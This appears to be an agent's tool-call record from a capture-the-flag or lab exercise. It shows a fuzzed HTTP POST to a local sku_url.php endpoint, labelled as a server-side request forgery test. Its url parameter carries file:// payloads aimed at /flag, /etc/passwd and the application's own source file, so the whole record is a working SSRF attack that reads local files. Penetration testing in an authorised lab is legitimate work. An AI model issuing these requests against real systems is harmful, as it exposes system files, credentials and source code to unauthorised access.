# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":3,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}","variables":{"u":["file%3A%2F%2F%2Fflag","file%3A%2F%2F%2Fetc%2Fpasswd","file%3A%2F%2Fvar%2Fwww%2Fhtml%2Fsku_url.php"]}},"identifier":"ssrf_file_scheme"}
```

